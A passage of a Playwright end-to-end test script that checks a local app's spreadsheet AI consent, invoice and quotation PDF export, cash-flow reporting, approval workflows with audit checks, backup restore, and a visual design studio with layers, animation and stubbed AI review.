  await page.locator('#saiQuestion').fill('Calculate twice the value in B2');
  await page.locator('#saiReview').click();
  await page.waitForFunction(()=>document.querySelector('#saiStatus')?.textContent?.includes('Explicit consent'));
  assert.equal(await page.locator('#saiProposal').isHidden(),true);

  // V6 approval validation never writes. A malicious or stale digest cannot apply changes.
  const validatingV6=await page.evaluate(async()=>{
    const response=await fetch('/api/spreadsheets/ai/validate',{
      method:'POST',credentials:'same-origin',
      headers:{'Content-Type':'application/json'},
      body:JSON.stringify({
        workbook:{name:'QA offline workbook',calculation_mode:'formulas',sheets:[{
          name:'Sheet1',rows:[['Item','Value'],['',20,null]]
        }]},
        sheet:0,target_cell:'C2',original:null,proposal:'=B2*2',mode:'formula',
        snapshot_sha256:'0'.repeat(64),approve:true
      })
    });
    return response.status;
  });
  assert.equal(validatingV6,409);
  await page.screenshot({path:path.join(output,'invoice-spreadsheet-v6-offline-ai.png')});

  await page.locator('#ssTabInvoice').click();
  await page.locator('#ssInvoiceNumber').fill('QA-2026-1');
  await page.locator('#ssSeller').fill('Example business, Birmingham');
  await page.locator('#ssCustomer').fill('Example customer, London');
  await page.locator('#ssIssued').fill('2026-11-07');
  await page.locator('#ssDue').fill('2026-12-07');
  await page.locator('#ssTax').fill('20');
  await page.locator('#ssInvoiceLines input[data-field="description"]').fill('V1 test service');
  await page.locator('#ssInvoiceLines input[data-field="quantity"]').fill('2');
  await page.locator('#ssInvoiceLines input[data-field="unit_price"]').fill('7.50');
  const invoiceChecking=page.waitForResponse(r=>r.url().includes('/api/spreadsheets/invoice/preview')&&
    r.request().method()==='POST');
  await page.locator('#ssPreview').click();
  assert.equal((await invoiceChecking).status(),200);
  await page.waitForFunction(()=>document.querySelector('#ssTotals')?.textContent?.includes('GBP 18.00'));
  const invoiceSaving=page.waitForResponse(r=>r.url().includes('/api/spreadsheets/invoice/save')&&
    r.request().method()==='POST');
  await page.locator('#ssInvoiceSave').click();
  assert.equal((await invoiceSaving).status(),200);
  const invoiceExporting=page.waitForResponse(r=>r.url().includes('/api/spreadsheets/invoice/export')&&
    r.request().method()==='POST');
  await page.locator('#ssInvoiceExport').click();
  const invoiceExported=await invoiceExporting;
  assert.equal(invoiceExported.status(),200);
  const invoiceData=await invoiceExported.json();
  assert.equal(invoiceData.draft_only,true);
  assert.equal(invoiceData.sent,false);
  assert.equal(invoiceData.totals.total,'18.00');
  await page.screenshot({path:path.join(output,'invoice-spreadsheet-v1-workspace.png')});

  // V4: actual browser -> local commercial API -> branded PDF document.
  await page.locator('#ssTabCommercial').click();
  await page.locator('#csBrandName').fill('QA Commerce Studio');
  await page.locator('#csKind').selectOption('quotation');
  await page.locator('#csReview').selectOption('reviewed');
  await page.locator('#csNumber').fill('QUOTE-QA-2026');
  await page.locator('#csDate').fill('2026-11-07');
  await page.locator('#csDue').fill('2026-12-07');
  await page.locator('#csSellerName').fill('QA Local Business Ltd');
  await page.locator('#csSellerAddress').fill('10 Example Square, Birmingham');
  await page.locator('#csCustomerName').fill('QA Customer Ltd');
  await page.locator('#csCustomerAddress').fill('22 Test Road, London');
  await page.locator('#csLines input[data-index="0"][data-field="description"]').fill('Development service');
  await page.locator('#csLines input[data-index="0"][data-field="quantity"]').fill('2');
  await page.locator('#csLines input[data-index="0"][data-field="unit_price"]').fill('19.99');
  await page.locator('#csLines input[data-index="0"][data-field="discount_percent"]').fill('10');
  await page.locator('#csOrderDiscount').fill('5');
  await page.locator('#csTaxRate').fill('20');
  await page.locator('#csTaxLabel').selectOption('VAT');
  const v4Previewing=page.waitForResponse(r=>
    r.url().includes('/api/spreadsheets/commercial/preview')&&r.request().method()==='POST');
  await page.locator('#csPreview').click();
  const v4Preview=await v4Previewing;
  assert.equal(v4Preview.status(),200);
  assert.equal((await v4Preview.json()).total,'41.02');
  await page.waitForFunction(() =>
    document.querySelector('#csTotals')?.textContent?.includes('GBP 41.02'));

  const customerSaving=page.waitForResponse(r=>
    r.url().includes('/api/spreadsheets/commercial/customer/save')&&r.request().method()==='POST');
  await page.locator('#csContactSave').click();
  assert.equal((await customerSaving).status(),200);
  await page.waitForFunction(()=>document.querySelector('#csContacts')?.options?.length>=2);

  const v4Saving=page.waitForResponse(r=>
    r.url().includes('/api/spreadsheets/commercial/save')&&r.request().method()==='POST');
  await page.locator('#csSave').click();
  const commercialSaved=await v4Saving;
  assert.equal(commercialSaved.status(),200);
  const v4Path=(await commercialSaved.json()).path;
  assert.ok(v4Path.endsWith('.commercial.json'));
  const v4Loaded=await page.request.get(base+'/api/spreadsheets/commercial/load?path='+
    encodeURIComponent(v4Path));
  assert.equal(v4Loaded.status(),200);
  assert.equal((await v4Loaded.json()).document.kind,'quotation');

  const v4Exporting=page.waitForResponse(r=>
    r.url().includes('/api/spreadsheets/commercial/export')&&r.request().method()==='POST');
  await page.locator('#csExport').click();
  const v4Exported=await v4Exporting;
  assert.equal(v4Exported.status(),200);
  const v4PDF=await v4Exported.json();
  assert.equal(v4PDF.draft_only,true);
  assert.equal(v4PDF.issued,false);
  assert.equal(v4PDF.sent,false);
  assert.equal(v4PDF.paid,false);
  assert.ok(v4PDF.path.endsWith('.pdf'));
  const pdfDownload=await page.request.get(base+'/api/files/download?path='+
    encodeURIComponent(v4PDF.path));
  assert.equal(pdfDownload.status(),200);
  assert.ok((await pdfDownload.body()).subarray(0,5).toString()==='%PDF-');
  await page.screenshot({path:path.join(output,'invoice-spreadsheet-v4-quotation-pdf.png')});

  // V5: user-confirmed cash, planned exclusion, private snapshots and real reporting.
  await page.locator('#ssTabFinance').click();
  await page.locator('#fiName').fill('QA cash-flow test');
  await page.locator('#fiOpening').fill('10.00');
  await page.locator('#fiFrom').fill('2026-01-01');
  await page.locator('#fiTo').fill('2026-12-31');
  await page.locator('#fiAdd').click();
  await page.locator('#fiEntries [data-index="0"][data-key="transaction_date"]').fill('2026-11-07');
  await page.locator('#fiEntries [data-index="0"][data-key="amount"]').fill('120.00');
  await page.locator('#fiEntries [data-index="0"][data-key="description"]').fill('Confirmed service receipt');
  await page.locator('#fiEntries [data-index="0"][data-key="status"]').selectOption('actual');
  await page.locator('#fiAdd').click();
  await page.locator('#fiEntries [data-index="1"][data-key="kind"]').selectOption('expense');
  await page.locator('#fiEntries [data-index="1"][data-key="amount"]').fill('20.00');
  await page.locator('#fiEntries [data-index="1"][data-key="description"]').fill('Confirmed software spend');
  await page.locator('#fiEntries [data-index="1"][data-key="status"]').selectOption('actual');
  await page.locator('#fiAdd').click();
  await page.locator('#fiEntries [data-index="2"][data-key="amount"]').fill('1000.00');
  await page.locator('#fiEntries [data-index="2"][data-key="description"]').fill('Forecast only');
  assert.equal(await page.locator('#fiEntries [data-index="2"][data-key="status"]').inputValue(),'planned');
  const analysingV5=page.waitForResponse(r=>
    r.url().includes('/api/spreadsheets/finance/analyse')&&r.request().method()==='POST');
  await page.locator('#fiAnalyse').click();
  const analysisResponse=await analysingV5;
  assert.equal(analysisResponse.status(),200);
  const financeReport=await analysisResponse.json();
  assert.equal(financeReport.revenue,'120.00');
  assert.equal(financeReport.expenses,'20.00');
  assert.equal(financeReport.operating_surplus,'100.00');
  assert.equal(financeReport.closing_cash,'110.00');
  assert.equal(financeReport.planned_revenue,'1000.00');
  assert.equal(financeReport.invoices_included,false);
  await page.waitForFunction(()=>document.querySelector('#fiMetrics')?.textContent?.includes('GBP 110.00'));
  assert.ok(await page.locator('#fiChart .fi-bar-track').count()>=2);

  const savingV5=page.waitForResponse(r=>
    r.url().includes('/api/spreadsheets/finance/save')&&r.request().method()==='POST');
  await page.locator('#fiSave').click();
  const savedV5=await savingV5;
  assert.equal(savedV5.status(),200);
  const financePath=(await savedV5.json()).path;
  assert.ok(financePath.endsWith('.finance.json'));
  const loadedV5=await page.request.get(base+'/api/spreadsheets/finance/load?path='+
    encodeURIComponent(financePath));
  assert.equal(loadedV5.status(),200);
  assert.equal((await loadedV5.json()).book.entries.length,3);

  const exportingV5=page.waitForResponse(r=>
    r.url().includes('/api/spreadsheets/finance/export')&&r.request().method()==='POST');
  await page.locator('#fiExportPDF').click();
  const exportedV5=await exportingV5;
  assert.equal(exportedV5.status(),200);
  const reportPDF=await exportedV5.json();
  assert.equal(reportPDF.verified,false);
  assert.ok(reportPDF.path.endsWith('.pdf'));
  const financePDFDownload=await page.request.get(base+'/api/files/download?path='+
    encodeURIComponent(reportPDF.path));
  assert.equal(financePDFDownload.status(),200);
  assert.equal((await financePDFDownload.body()).subarray(0,5).toString(),'%PDF-');
  await page.screenshot({path:path.join(output,'invoice-spreadsheet-v5-financial-dashboard.png')});

  // V7 real browser: private saved quotation + manually entered finance snapshot,
  // review-only approval, audit chaining, and zero source/accounting mutation.
  await page.locator('#ssTabWorkflows').click();
  await page.locator('#wfRefresh').click();
  await page.waitForFunction(()=>document.querySelector('#wfSource')?.options?.length>=4);
  await page.locator('#wfSource').selectOption(v4Path);
  await page.locator('#wfRelated').selectOption(financePath);
  await page.locator('#wfPurpose').selectOption('cash_reconciliation_review');
  await page.locator('#wfNote').fill('Check quotation totals against the separate manual cash ledger, without posting entries.');
  await page.locator('#wfCreateConfirm').check();
  acceptMwDialog();
  const creatingWorkflow=page.waitForResponse(r=>
    r.url().includes('/api/spreadsheets/workflows/create')&&r.request().method()==='POST');
  await page.locator('#wfCreate').click();
  const createdWorkflow=await creatingWorkflow;
  assert.equal(createdWorkflow.status(),200,await createdWorkflow.text());
  const workflowRecord=await createdWorkflow.json();
  assert.equal(workflowRecord.status,'pending');
  assert.equal(workflowRecord.approved,false);
  assert.equal(workflowRecord.source_path,v4Path);
  assert.equal(workflowRecord.related_path,financePath);
  assert.equal(workflowRecord.events.length,1);
  await page.waitForFunction(()=>document.querySelector('#wfDetail')?.textContent?.includes('pending'));
  assert.equal(await page.locator('#wfApprove').isDisabled(),false);
  await page.locator('#wfReason').fill('I verified the saved evidence and acknowledge the review only.');
  await page.locator('#wfDecisionConfirm').check();
  acceptMwDialog();
  const approvingWorkflow=page.waitForResponse(r=>
    r.url().includes('/api/spreadsheets/workflows/decide')&&r.request().method()==='POST');
  await page.locator('#wfApprove').click();
  const approvedWorkflow=await approvingWorkflow;
  assert.equal(approvedWorkflow.status(),200,await approvedWorkflow.text());
  const approval=await approvedWorkflow.json();
  assert.equal(approval.status,'approved');
  assert.equal(approval.sources_modified,false);
  assert.equal(approval.financial_postings,0);
  assert.equal(approval.issued,false);
  const wfAudit=await page.request.get(base+'/api/spreadsheets/workflows/verify');
  assert.equal(wfAudit.status(),200);
  assert.equal((await wfAudit.json()).event_count,2);
  const v7Original=await page.request.get(base+'/api/spreadsheets/commercial/load?path='+
    encodeURIComponent(v4Path));
  assert.equal(v7Original.status(),200);
  assert.equal((await v7Original.json()).document.review_state,'reviewed');
  const v7Finance=await page.request.get(base+'/api/spreadsheets/finance/load?path='+
    encodeURIComponent(financePath));
  assert.equal(v7Finance.status(),200);
  assert.equal((await v7Finance.json()).book.entries.length,3);
  assert.equal(await page.locator('#wfApprove').isDisabled(),true);
  await page.screenshot({path:path.join(output,'invoice-spreadsheet-v7-workflow-audit.png')});

  // V8 real browser: keyboard-accessible release tab, private archive, SHA-256
  // verification, consented copy-only restore, unchanged original documents.
  await page.locator('#ssTabWorkflows').focus();
  await page.keyboard.press('ArrowRight');
  assert.equal(await page.locator('#ssTabRelease').getAttribute('aria-selected'),'true');
  assert.equal(await page.locator('#ssRelease').isVisible(),true);
  await page.waitForFunction(()=>document.querySelector('#srReleaseStatus')?.textContent==='Release blocked');
  const releaseReadiness=await page.request.get(base+'/api/spreadsheets/release/readiness');
  assert.equal(releaseReadiness.status(),200);
  assert.equal((await releaseReadiness.json()).release_ready,false);

  acceptMwDialog();
  const creatingV8=page.waitForResponse(r=>
    r.url().includes('/api/spreadsheets/release/create')&&r.request().method()==='POST');
  await page.locator('#srCreate').click();
  const v8Created=await creatingV8;
  assert.equal(v8Created.status(),200,await v8Created.text());
  const v8Backup=await v8Created.json();
  assert.ok(v8Backup.path.endsWith('.zip'));
  assert.ok(v8Backup.records>=3);
  assert.equal(v8Backup.workflow_history_included,true);
  assert.equal(v8Backup.source_files_changed,false);
  assert.equal(v8Backup.encrypted,false);
  const zipDownload=await page.request.get(base+'/api/files/download?path='+
    encodeURIComponent(v8Backup.path));
  assert.equal(zipDownload.status(),200);
  assert.equal((await zipDownload.body()).subarray(0,2).toString(),'PK');
  await page.waitForFunction(()=>document.querySelector('#srBackups')?.value?.endsWith('.zip'));

  const verifyingV8=page.waitForResponse(r=>
    r.url().includes('/api/spreadsheets/release/verify')&&r.request().method()==='POST');
  await page.locator('#srVerify').click();
  const v8Verified=await verifyingV8;
  assert.equal(v8Verified.status(),200,await v8Verified.text());
  assert.equal((await v8Verified.json()).valid,true);
  await page.locator('#srRestore').click();
  await page.waitForFunction(()=>document.querySelector('#srStatus')?.textContent?.includes('RESTORE COPIES'));
  await page.locator('#srAcknowledgement').fill('RESTORE COPIES');
  await page.locator('#srNoOverwrite').check();
  acceptMwDialog();
  const restoringV8=page.waitForResponse(r=>
    r.url().includes('/api/spreadsheets/release/restore')&&r.request().method()==='POST');
  await page.locator('#srRestore').click();
  const v8Restored=await restoringV8;
  assert.equal(v8Restored.status(),200,await v8Restored.text());
  const v8Result=await v8Restored.json();
  assert.equal(v8Result.original_records_overwritten,false);
  assert.equal(v8Result.live_workflow_history_replaced,false);
  assert.equal(v8Result.financial_postings,0);
  assert.equal(v8Result.records,v8Backup.records);
  assert.ok(v8Result.archived_workflow_evidence.endsWith('.sqlite3'));
  const v8Original=await page.request.get(base+'/api/spreadsheets/commercial/load?path='+
    encodeURIComponent(v4Path));
  assert.equal(v8Original.status(),200);
  assert.equal((await v8Original.json()).document.review_state,'reviewed');
  const v8Audit=await page.request.get(base+'/api/spreadsheets/workflows/verify');
  assert.equal(v8Audit.status(),200);
  assert.equal((await v8Audit.json()).event_count,2);
  await page.screenshot({path:path.join(output,'invoice-spreadsheet-v8-recovery-readiness.png')});

  await page.locator('#newChat').click();
  await page.locator('.hero h2').waitFor();
  // Visual Studio uses the genuine Python scene renderer, not a mock screenshot.
  await page.locator('.nav [data-page="visual"]').click();
  await page.locator('#vsPreview').waitFor();
  await page.waitForFunction(() => document.querySelector('#vsPreview')?.naturalWidth > 0);
  assert.equal(await page.locator('#vsStage').getAttribute('aria-busy'), 'false');
  assert.equal(await page.locator('#vsElement option').count() > 4, true);
  await page.screenshot({ path: path.join(output, 'visual-studio-workflow.png') });
  // New layer stack: selecting, locking and visibility must affect actual exports.
  assert.ok(await page.locator('#vsLayers [data-layer-key="group:stage0"]').count() >= 3,
    'workflow group layer controls must exist');
  await page.locator('#vsLayers [data-layer-key="group:stage0"][data-layer-act="select"]').click();
  await page.locator('#vsLayers [data-layer-key="group:stage0"][data-layer-act="lock"]').click();
  assert.equal(await page.locator('#vsDelete').isDisabled(), true, 'locked layer forbids deletion');
  await page.locator('#vsLayers [data-layer-key="group:stage0"][data-layer-act="lock"]').click();
  assert.equal(await page.locator('#vsDelete').isDisabled(), false, 'unlock restores editing');
  await page.locator('#vsLayers [data-layer-key="group:stage0"][data-layer-act="visibility"]').click();
  assert.equal(await page.locator('#vsLayers [data-layer-key="group:stage0"][data-layer-act="visibility"]').getAttribute('aria-pressed'), 'true');
  await page.locator('#vsLayers [data-layer-key="group:stage0"][data-layer-act="visibility"]').click();
  // Drag the native corner grip and verify the editable source geometry changes.
  const widthBefore = Number(await page.locator('#vsProperties [data-key="w"]').inputValue());
  const grip = await page.locator('.vs-resize-handle').boundingBox();
  assert.ok(grip, 'selected grouped card must expose a resize handle');
  await page.mouse.move(grip.x + grip.width / 2, grip.y + grip.height / 2);
  await page.mouse.down();
  await page.mouse.move(grip.x + grip.width / 2 + 24, grip.y + grip.height / 2 + 13, { steps: 6 });
  await page.mouse.up();
  const widthAfter = Number(await page.locator('#vsProperties [data-key="w"]').inputValue());
  assert.ok(widthAfter > widthBefore, 'drag-resize must update native element width');
  await page.screenshot({ path: path.join(output, 'visual-studio-layers-resize.png') });
  // v10: real keyframe motion on native groups, not CSS-only fake playback.
  assert.equal(await page.locator('#vsAdvExport').evaluate(el => el.open), false, 'advanced export is collapsed by default');
  await openVisualSection('vsAdvExport');
  await openVisualSection('vsAdvDesign');
  await openVisualSection('vsAdvAdd');
  await page.locator('#vsFormat').selectOption('gif');
  await page.locator('#vsEffect').selectOption('keyframes');
  assert.equal(await page.locator('#vsTimeline').isVisible(),true);
  assert.equal(await page.locator('.vs-motion-track').count(),3);
  await page.locator('#vsPlayhead').evaluate(input=>{
    input.value='50';input.dispatchEvent(new Event('input',{bubbles:true}));
  });
  await page.locator('[data-motion-add="stage0"]').click();
  assert.equal(await page.locator('[data-motion-select="stage0"] option').count(),3);
  assert.equal(await page.locator('[data-motion-select="stage0"]').inputValue(),'1');
  await page.locator('.vs-motion-track[data-motion-group="stage0"] [data-motion-field="dx"]').fill('45');
  await page.locator('.vs-motion-track[data-motion-group="stage0"] [data-motion-field="dx"]').press('Tab');
  assert.equal(await page.locator('.vs-motion-track[data-motion-group="stage0"] [data-motion-field="dx"]').inputValue(),'45');
  await page.locator('.vs-motion-track[data-motion-group="stage0"] [data-motion-easing="stage0"]').selectOption('ease-in');
  const motionResponse=page.waitForResponse(r=>r.url().includes('/api/visual/studio/animation-preview')&&
    r.request().method()==='POST');
  await page.locator('#vsMotionPlay').click();
  const playback=await motionResponse;
  assert.equal(playback.status(),200,await playback.text());
  assert.match((await playback.json()).image,/^data:image\/gif;base64,/);
  await page.waitForFunction(()=>document.querySelector('#vsPreview')?.src?.startsWith('data:image/gif;base64,'));
  await page.locator('#vsMotionStop').click();
  await page.waitForFunction(()=>document.querySelector('#vsPreview')?.src?.startsWith('data:image/png;base64,')&&
    document.querySelector('#vsStage')?.getAttribute('aria-busy')==='false');
  await page.screenshot({path:path.join(output,'visual-studio-v10-keyframe-timeline.png')});
  // Switching back to the original v2 layer timeline must remain compatible.
  // A sequence timeline exposes group keyframes and renders the selected frame.
  await page.locator('#vsFormat').selectOption('gif');
  await page.locator('#vsEffect').selectOption('sequence');
  assert.equal(await page.locator('#vsTimeline').isVisible(), true);
  assert.equal(await page.locator('#vsTracks input[type="range"]').count(), 3);
  await page.locator('#vsPlayhead').evaluate(input => {
    input.value = '75';
    input.dispatchEvent(new Event('input', { bubbles: true }));
  });
  await page.waitForFunction(() => /Structural checks passed/.test(document.querySelector('#vsStatus')?.textContent || '') &&
    document.querySelector('#vsStage')?.getAttribute('aria-busy') === 'false');
  await page.locator('#vsTimeline').scrollIntoViewIfNeeded();
  await page.screenshot({ path: path.join(output, 'visual-studio-timeline.png') });
  await page.locator('#vsAddText').click();
  await page.locator('#vsProperties textarea[data-key="text"]').fill('Exact source copy');
  await page.locator('#vsProperties textarea[data-key="text"]').press('Tab');
  await page.waitForFunction(() => document.querySelector('#vsStage')?.getAttribute('aria-busy') === 'false');
  await page.locator('#vsSave').click();
  await page.waitForFunction(() => document.querySelectorAll('#vsDraft option').length > 1);
  await page.locator('#vsFormat').selectOption('gif');
  assert.equal(await page.locator('#vsFrames').isVisible(), true);
  assert.equal(await page.locator('#vsEffect').inputValue(), 'sequence', 'timeline setting must survive draft save');
  await page.locator('#vsFrames').fill('10');
  // File format and editability are independent: a GIF can keep native layers.
  await page.locator('#vsOutputMode').selectOption('layered');
  await page.locator('#vsExport').click();
  await page.locator('#vsOutput:not([hidden])').waitFor();
  assert.match(await page.locator('#vsOutput').innerText(), /Download GIF/);
  assert.match(await page.locator('#vsOutput').innerText(), /Download editable layers/);
  await page.waitForFunction(() => document.querySelector('#vsStage')?.getAttribute('aria-busy') === 'false');
  await page.screenshot({ path: path.join(output, 'visual-studio-gif.png') });
  // Every supported picture has an Edit layers action in Files.
  await page.locator('.nav [data-page="files"]').click();
  await page.locator('[data-dir="artifacts"]').first().click();
  await page.locator('[data-dir="artifacts/visual-studio"]').first().click();
  await page.locator('[data-studio-image$=".gif"]').first().click();
  try {
    await openVisualSection('vsAdvExport');
    await page.locator('#vsOutputMode').waitFor({ timeout: 10000 });
  } catch (err) {
    const state = await page.evaluate(() => ({
      hash: location.hash,
      pageTitle: document.querySelector('h1')?.textContent || "",
      outputModeCount: document.querySelectorAll('#vsOutputMode').length,
      notice: document.querySelector('.toast')?.textContent || ""
    }));
    throw new Error('Image layer reopen failed: ' + JSON.stringify({ state, pageErrors: errors, reason: err.message }));
  }
  await page.waitForFunction(() => document.querySelector('#vsPreview')?.naturalWidth > 0 &&
    document.querySelector('#vsStage')?.getAttribute('aria-busy') === 'false');
  assert.equal(await page.locator('#vsOutputMode').inputValue(), 'layered',
    'opening an exported image must restore an editable Visual Studio project');
  assert.ok(await page.locator('#vsElement option').count() > 3,
    'native generated GIF must reopen its independently editable source layers');
  await page.screenshot({ path: path.join(output, 'visual-studio-reopen-layers.png') });
  // Inspection is always review-first: a valid scene is not silently mutated.
  await openVisualSection('vsAdvDesign');
  await openVisualSection('vsAdvAdd');
  await page.locator('#vsInspect').click();
  await page.locator('#vsRepairReview:not([hidden])').waitFor();
  assert.match(await page.locator('#vsRepairSummary').innerText(), /proposed field changes/);
  await page.locator('#vsDismissRepair').click();
  assert.equal(await page.locator('#vsRepairReview').isVisible(), false);
  await page.screenshot({ path: path.join(output, 'visual-studio-repair-review.png') });
  // v5: repair choices are independent; a partial selection with an
  // unresolved contrast problem must never become applicable.
  await chooseVisualTemplate('blank');
  for (let i = 0; i < 2; i++) {
    await page.locator('#vsAddText').click();
    await page.locator('#vsProperties [data-key="colour"]').fill('#ffffff');
    await page.locator('#vsProperties [data-key="colour"]').dispatchEvent('change');
  }
  await page.locator('#vsInspect').click();
  await page.locator('#vsRepairReview:not([hidden])').waitFor();
  assert.ok(await page.locator('[data-repair-index]').count() >= 2,
    'two unreadable labels must produce individual selectable corrections');
  assert.equal(await page.locator('#vsRepairOriginal').isVisible(), true,
    'before image must render the actual unmodified flawed canvas');
  await page.locator('#vsRepairNone').click();
  assert.equal(await page.locator('#vsApplyRepair').isDisabled(), true);
  await page.locator('#vsRepairAll').click();
  await page.locator('#vsRepairImage:visible').waitFor();
  assert.equal(await page.locator('#vsApplyRepair').isEnabled(), true);
  await page.locator('[data-repair-index]').first().uncheck();
  await page.waitForFunction(() =>
    /Cannot apply this selection/.test(document.querySelector('#vsRepairRemaining')?.textContent || ''));
  assert.equal(await page.locator('#vsApplyRepair').isDisabled(), true,
    'selecting one contrast fix must not bypass the remaining quality issue');
  await page.locator('#vsRepairAll').click();
  await page.locator('#vsRepairImage:visible').waitFor();
  await page.screenshot({ path: path.join(output, 'visual-studio-v5-selective-before-after.png') });
  await page.locator('#vsApplyRepair').click();
  assert.equal(await page.locator('#vsRepairReview').isVisible(), false);
  assert.equal(await page.locator('#vsUndo').isEnabled(), true);
  await page.locator('#vsUndo').click();
  assert.equal(await page.locator('#vsElement option').count(), 3,
    'undo must restore original editable objects without losing layers');
  // v6: exercise the real review UI contract with a stubbed model response;
  // no downloaded Ollama model or cloud provider is required in CI.
  await page.route('**/api/visual/studio/ai-review', async route => {
    await route.fulfill({ status: 200, contentType: 'application/json',
      body: JSON.stringify({
        model: 'test-local-vision', provider: 'ollama-local',
        changed: true, requires_approval: true,
        summary: 'Local AI reviewed this design. No edits applied.',
        original_preview: null,
        changes: [
          { index: 0, field: 'colour', old: '#ffffff', new: '#172638', reason: 'Improve headline readability.' },
          { index: 1, field: 'colour', old: '#ffffff', new: '#172638', reason: 'Improve label readability.' },
        ],
        design_notes: [
          { category: 'typography', layer: 1, message: 'Check headline hierarchy at final size.' },
        ],
      }) });
  });
  await page.locator('#vsAIReview').click();
  await page.locator('#vsRepairReview:not([hidden])').waitFor();
  assert.match(await page.locator('#vsReviewHeading').innerText(), /Local AI design review/);
  assert.match(await page.locator('#vsRepairSummary').innerText(), /test-local-vision/);
  assert.match(await page.locator('#vsRepairNotes').innerText(), /headline hierarchy/);
  assert.equal(await page.locator('[data-repair-index]').count(), 2,
    'AI edits must use independently selectable review checkboxes');
  await page.locator('#vsRepairNone').click();
  assert.equal(await page.locator('#vsApplyRepair').isDisabled(), true);
  await page.locator('#vsRepairAll').click();
  await page.locator('#vsRepairImage:visible').waitFor();
  assert.equal(await page.locator('#vsApplyRepair').isEnabled(), true);
  await page.screenshot({ path: path.join(output, 'visual-studio-v6-local-ai-review.png') });
  await page.locator('#vsApplyRepair').click();
  assert.equal(await page.locator('#vsRepairReview').isVisible(), false);
  await page.locator('#vsUndo').click();
  await page.unroute('**/api/visual/studio/ai-review');
  // v7: choose independent objects, distribute, align and group via the
  // actual editor, not a duplicated test-only geometry implementation.
  acceptMwDialog();
  await chooseVisualTemplate('workflow');
  acceptMwDialog();
  await chooseVisualTemplate('blank');
  for (const [x, y] of [[140,120],[340,250],[550,400]]) {
    await page.locator('#vsAddIcon').click();
    await page.locator('#vsProperties [data-key="x"]').fill(String(x));
    await page.locator('#vsProperties [data-key="x"]').press('Tab');
    await page.locator('#vsProperties [data-key="y"]').fill(String(y));
    await page.locator('#vsProperties [data-key="y"]').press('Tab');
  }
  await page.locator('#vsSelectAll').click();
  assert.match(await page.locator('#vsSelectedCount').innerText(), /3 layers selected/);
  assert.equal(await page.locator('#vsDistribute').isEnabled(), true);
  await page.locator('#vsDistributeMode').selectOption('horizontal');
  await page.locator('#vsDistribute').click();
  await page.waitForFunction(() => document.querySelector('#vsStage')?.getAttribute('aria-busy') === 'false');
  await page.locator('#vsClearSelection').click();
  const layerButtons=page.locator('#vsLayers [data-layer-act="select"]');
  await layerButtons.nth(0).click();
  await layerButtons.nth(1).click({modifiers:['Shift']});
  assert.match(await page.locator('#vsSelectedCount').innerText(), /2 layers selected/);
  assert.equal(await page.locator('#vsAlign').isEnabled(), true);
  await page.locator('#vsAlignMode').selectOption('left');
  await page.locator('#vsAlign').click();
  await page.waitForFunction(() => document.querySelector('#vsStage')?.getAttribute('aria-busy') === 'false');
  await page.locator('#vsGroup').click();
  assert.ok(await page.locator('#vsLayers [data-layer-key^="group:studio_group_"]').count() >= 3,
    'two native objects must become a group unit with visibility, lock and order controls');
  assert.equal(await page.locator('#vsUngroup').isEnabled(), true);
  await page.screenshot({path:path.join(output,'visual-studio-v7-group-align.png')});
  await page.locator('#vsUngroup').click();
  assert.match(await page.locator('#vsSelectedCount').innerText(), /2 layers selected/);
  await page.locator('#vsUndo').click();
  assert.equal(await page.locator('#vsLayers [data-layer-key^="group:studio_group_"]').count() >= 3, true,
    'Undo must restore the grouped layer without losing original object editability');
  await page.locator('#vsRedo').click();
  assert.equal(await page.locator('#vsSnap').isChecked(), true);
  // Undo/Redo intentionally clear ephemeral multi-selection so stale item
  // indices cannot point at changed group membership.
  assert.match(await page.locator('#vsSelectedCount').innerText(), /0 layers selected/);
  await page.locator('#vsSelectAll').click();
  assert.match(await page.locator('#vsSelectedCount').innerText(), /3 layers selected/);
  await page.locator('#vsClearSelection').click();
  assert.match(await page.locator('#vsSelectedCount').innerText(), /0 layers selected/);
  // v8: save and reopen a genuinely multi-page editable project. In all-page
  // PDF/PPTX mode, every canvas must be rendered, not just the current one.
  acceptMwDialog();
  await chooseVisualTemplate('workflow');
  acceptMwDialog();
  await chooseVisualTemplate('blank');
  await page.locator('#vsAddText').click();
  await page.locator('#vsProperties [data-key="text"]').fill('First page');
  await page.locator('#vsProperties [data-key="text"]').press('Tab');
  await addVisualPage(2);
  assert.equal(await page.locator('#vsPageTabs [data-page-index]').count(),2);
  assert.match(await page.locator('#vsPageCount').innerText(),/2 \/ 2/);
  await page.locator('#vsPageName').fill('Second page');
  await page.locator('#vsPageName').press('Tab');
  await page.locator('#vsAddText').click();
  await page.locator('#vsProperties [data-key="text"]').fill('Second page text');
  await page.locator('#vsProperties [data-key="text"]').press('Tab');
  await page.locator('#vsPageTabs [data-page-index="0"]').click();
  assert.match(await page.locator('#vsPageCount').innerText(),/1 \/ 2/);
  assert.equal(await page.locator('#vsElement option').count(),2,
    'returning to page one restores its editable object');
  await page.locator('#vsPageDuplicate').click();
  assert.equal(await page.locator('#vsPageTabs [data-page-index]').count(),3);
  await page.locator('#vsPageUp').click();
  assert.match(await page.locator('#vsPageCount').innerText(),/1 \/ 3/);
  acceptMwDialog();
  await page.locator('#vsPageDelete').click();
  // The duplicate was removed; original pages and their exact text remain.
  await page.waitForFunction(() => document.querySelectorAll('#vsPageTabs [data-page-index]').length === 2);
  assert.equal(await page.locator('#vsPageTabs [data-page-index]').count(),2);
  await page.locator('#vsPageTabs [data-page-index="0"]').click();
  assert.equal(await page.locator('#vsPageName').inputValue(),'Page 1');
  const saving=page.waitForResponse(r=>r.url().includes('/api/visual/studio/document/save')&&
    r.request().method()==='POST');
  await page.locator('#vsSave').click();
  const savedResponse=await saving;
  assert.equal(savedResponse.status(),200,await savedResponse.text());
  const savedDoc=(await savedResponse.json()).path;
  await page.waitForFunction(path=>document.querySelector('#vsDraft')?.value===path,savedDoc);
  assert.ok(savedDoc.endsWith('.design.json'));
  await page.locator('#vsLoad').click();
  assert.equal(await page.locator('#vsPageTabs [data-page-index]').count(),2);
  assert.equal(await page.locator('#vsPageTabs [data-page-index="1"]').innerText().then(x=>x.includes('Second page')),true);
  await page.locator('#vsFormat').selectOption('pptx');
  await page.locator('#vsOutputMode').selectOption('layered');
  assert.match(await page.locator('#vsPageExportHint').innerText(),/All 2 pages/);
  const exportingSlides=page.waitForResponse(r=>r.url().includes('/api/visual/studio/document/export')&&
    r.request().method()==='POST');
  await page.locator('#vsExport').click();
  const slidesResponse=await exportingSlides;
  assert.equal(slidesResponse.status(),200,await slidesResponse.text());
  assert.equal((await slidesResponse.json()).page_count,2);
